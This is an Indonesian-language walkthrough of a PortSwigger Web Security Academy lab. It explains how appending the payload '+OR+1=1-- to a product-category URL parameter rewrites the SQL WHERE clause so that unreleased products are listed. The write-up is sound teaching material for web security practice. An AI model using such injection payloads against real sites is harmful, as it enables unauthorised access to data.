# PortSwigger

## SQL injection vulnerability in WHERE clause allowing retrieval of hidden data 


![alt text](image.png)

Lab ini berfokus pada SQL Injection di WHERE clause. Ketika user memilih kategori, ini merupakan query asli yang dijalankan 

    SELECT * FROM products WHERE category = 'Gifts' AND released = 1.
Tujuan kita adalah menampilkan produk yang belum dirilis (released = 0) dengan memanipulasi parameter kategori produk.

![alt text](image-1.png)
Saat mengakses kategori Corporate gifts, terdapat params https://0aa2009b04b1c525818162d4005b0055.web-security-academy.net/filter?category=Corporate+gifts. Sehingga query nya pasti 

     SELECT * FROM products WHERE category = 'Corporate gifts' AND released = 1
Oleh karena itu kita cukup menambahkan '+OR+1=1-- di akhir agar seluruh produk tampil termasuk hidden products. Sehingga query menjadi

    SELECT * FROM products WHERE category = 'Corporate gifts'+OR+1=1-- AND released = 1
Payload '+OR+1=1-- memanfaatkan logika OR 1=1 yang selalu bernilai TRUE, sehingga seluruh produk akan ditampilkan, termasuk yang belum dirilis. Selain itu, komentar SQL -- query released = 1 diabaikan, sehingga filter untuk produk yang dirilis tidak berlaku.
![alt text](image-2.png)




